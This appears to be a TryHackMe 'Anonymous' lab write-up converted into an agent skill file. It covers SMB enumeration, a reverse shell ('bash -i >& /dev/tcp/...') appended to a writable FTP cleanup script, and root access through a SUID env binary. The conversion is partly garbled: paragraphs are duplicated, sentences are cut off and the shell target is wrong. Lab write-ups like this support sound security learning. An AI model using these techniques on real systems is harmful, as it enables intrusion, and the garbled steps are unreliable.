---
id: challenge-anonymous-75f433
name: Anonymous
description: Use nmap nmap -sC -sV -vv -oN nmap.txt -p- IP Answer: 4 Ports open:
category: misc
triggers: [anonymous, general, unknown]
tools: [nmap, wget, netcat, python, file, smbclient]
artifacts: [.txt, .log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: xnomas-tryhackme-writeups-e91460bef139
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Anonymous

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-tryhackme-writeups-e91460bef139.json` (`TECH-988C0444F9948CE9`)
**Source validation:** `imported`

## When to use

- Anonymous
- general
- Unknown

## Steps

### 1. Enumerate the machine. How many ports are open?

Use nmap nmap -sC -sV -vv -oN nmap.txt -p- IP Answer: 4 Ports open: Documented artifact: 21 22 445 139

### 2. What service is running on ports 139 and 445?

View the nmap output: cat nmap.txt Answer: smb

**Expected:** 139/tcp open netbios-ssn syn-ack ttl 63 Samba smbd 3.X - 4.X (workgroup: WORKGROUP) 445/tcp open netbios-ssn syn-ack ttl 63 Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)

### 3. Files got:

At first glace, nothing good.

**Expected:** clean.sh removed_files.log to_do.txt

### 4. smb-enum-shares

Became desperate, so I tried this.

```bash
nmap --script smb-enum-shares -p 445,139 {target_ip}
Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-02 16:36 EST
Nmap scan report for {target_ip}
Host is up (0.048s latency).

PORT    STATE SERVICE
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Host script results:
| smb-enum-shares:
|   account_used: guest
|   \\{target_ip}\IPC$:
|     Type: STYPE_IPC_HIDDEN
|     Comment: IPC Service (anonymous server (Samba, Ubuntu))
|     Users: 1
|     Max Users: 
|     Path: C:\tmp
|     Anonymous access: READ/WRITE
|     Current user access: READ/WRITE
|   \\{target_ip}\pics:
|     Type: STYPE_DISKTREE
|     Comment: My SMB Share Directory for Pics
|     Users: 0
|     Max Users: 
|     Path: C:\home\namelessone\pics
|     Anonymous access: READ
|     Current user access: READ
|   \\{target_ip}\print$:
|     Type: STYPE_DISKTREE
|     Comment: Printer Drivers
|     Users: 0
|     Max Users: 
|     Path: C:\var\lib\samba\printers
|     Anonymous access: 
|_    Current user access:
```

### 5. Answer

pics smbclient //IP/pics -U " "%" " and we get a list:

**Expected:** corgo2.jpg puppos.jpg

### 6. user.txt

take what I said back, we could use clean.sh to get a reverse shell from I appended this to file in ftp using append clean.sh run nc -lvnp 8888 in another tab and we are good to go! Then just cat the user flag.

```bash
tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

### 7. user.txt (command 2)

take what I said back, we could use clean.sh to get a reverse shell from I appended this to file in ftp using append clean.sh run nc -lvnp 8888 in another tab and we are good to go! Then just cat the user flag.

```bash
bash -i >& /dev/tcp/{target_ip}/8888 0>&1;
```

### 8. Escalation

running id the user is in groups 4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd) but we dont know the sudo password. Lets run find for suid binaries Now.... After linpeas finished, I realized that it found SUID binaries, that I overlooked in find. Especially env. run The root flag is in the /root/ directory

```bash
find / -type f -user root -perm /4000 2>/dev/null
```

**Expected:** env /bin/bash -p

### 9. Escalation (command 2)

running id the user is in groups 4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd) but we dont know the sudo password. Lets run find for suid binaries Now.... After linpeas finished, I realized that it found SUID binaries, that I overlooked in find. Especially env. run The root flag is in the /root/ directory

```bash
python3 -m http.server --bind LHOST_IP 9999
```

**Expected:** env /bin/bash -p

## Placeholders to review

`EST`, `PORT`, `STATE`, `SERVICE`, `IPC`, `STYPE_IPC_HIDDEN`, `READ`, `WRITE`, `STYPE_DISKTREE`, `SMB`, `LINE`, `LHOST_IP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
